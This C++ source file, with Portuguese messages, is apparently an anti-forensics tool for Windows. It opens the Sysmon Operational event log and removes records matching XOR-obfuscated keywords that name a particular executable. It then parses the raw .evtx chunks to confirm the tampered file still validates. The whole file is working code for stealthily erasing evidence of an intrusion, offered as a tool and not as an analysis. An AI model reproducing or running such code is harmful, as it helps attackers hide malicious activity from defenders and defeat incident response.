#include "wipe_logs.hpp"
#include "evtx_stealth.hpp"
#include "xor/xor.hpp"
#include <cstdio>

static void setup() {
    SetConsoleOutputCP(CP_UTF8);
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD m = 0;
    if (GetConsoleMode(h, &m))
        SetConsoleMode(h, m | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
}

void limpar() {
    setup();
    printf("\n  \x1b[1mevtx\x1b[0m\n\n");

    evtx e;
    printf("  \x1b[2m\xc2\xb7\x1b[0m abrindo\n"); fflush(stdout);

    if (!e.abre()) {
        printf("  \x1b[31m\xc2\xb7\x1b[0m \x1b[2mfailed\x1b[0m\n\n");
        fflush(stdout);
        return;
    }

    printf("  \x1b[32m\xc2\xb7\x1b[0m aberto\n"); fflush(stdout);
    e.espera(3000);

    printf("  \x1b[2m\xc2\xb7\x1b[0m eventos antes:\n"); fflush(stdout);
    system("wevtutil gli Microsoft-Windows-Sysmon/Operational 2>&1 | findstr /i \"numberOfLogRecords\"");
    fflush(stdout);

    std::vector<std::wstring> kws = {
        xorstr(L"C:\\Users\\Administrator\\Desktop\\SS\\muriellindo.exe"),
        xorstr(L"muriellindo.exe"),
        xorstr(L"muriellindo"),
    };
    int total = e.limpa(kws);
    printf("  \x1b[2m\xc2\xb7\x1b[0m patched   \x1b[2m%d\x1b[0m\n", total); fflush(stdout);

    
    Sleep(300);
    {
        const wchar_t* fpath = L"C:\\Windows\\System32\\winevt\\Logs\\Microsoft-Windows-Sysmon%4Operational.evtx";
        HANDLE hf = CreateFileW(fpath, GENERIC_READ, FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE,
            nullptr, OPEN_EXISTING, 0, nullptr);
        if (hf != INVALID_HANDLE_VALUE) {
            LARGE_INTEGER fsz = {};
            GetFileSizeEx(hf, &fsz);
            std::vector<BYTE> fbuf((size_t)fsz.QuadPart);
            DWORD fr = 0;
            ReadFile(hf, fbuf.data(), (DWORD)fsz.QuadPart, &fr, nullptr);
            CloseHandle(hf);
            int total_recs = 0, chunk_n = 0;
            UINT32 co = 4096;
            while (co + 65536 <= (UINT32)fsz.QuadPart) {
                BYTE* c = fbuf.data() + co;
                if (memcmp(c, "ElfChnk\0", 8) == 0) {
                    UINT32 fso; memcpy(&fso, c + 0x30, 4);
                    UINT32 o = 0x200;
                    while (o + 24 <= fso && o + 24 <= 65536) {
                        UINT32 mag, sz; memcpy(&mag, c+o, 4); memcpy(&sz, c+o+4, 4);
                        if (mag != 0x00002A2A) break;
                        if (sz < 28 || o+sz > fso) break;
                        UINT32 trail; memcpy(&trail, c+o+sz-4, 4);
                        if (trail != sz) break;
                        total_recs++; o += sz;
                    }
                    chunk_n++;
                }
                co += 65536;
            }
            printf("  \x1b[2m\xc2\xb7\x1b[0m arquivo: %d chunks, %d records validos\n", chunk_n, total_recs);
            fflush(stdout);
        }
    }

    printf("\n");
    if (total > 0)
        printf("  \x1b[32m\xc2\xb7\x1b[0m done   \x1b[2m%d patched\x1b[0m\n\n", total);
    else
        printf("  \x1b[2m\xc2\xb7\x1b[0m done   \x1b[2m0 found\x1b[0m\n\n");
    fflush(stdout);
}
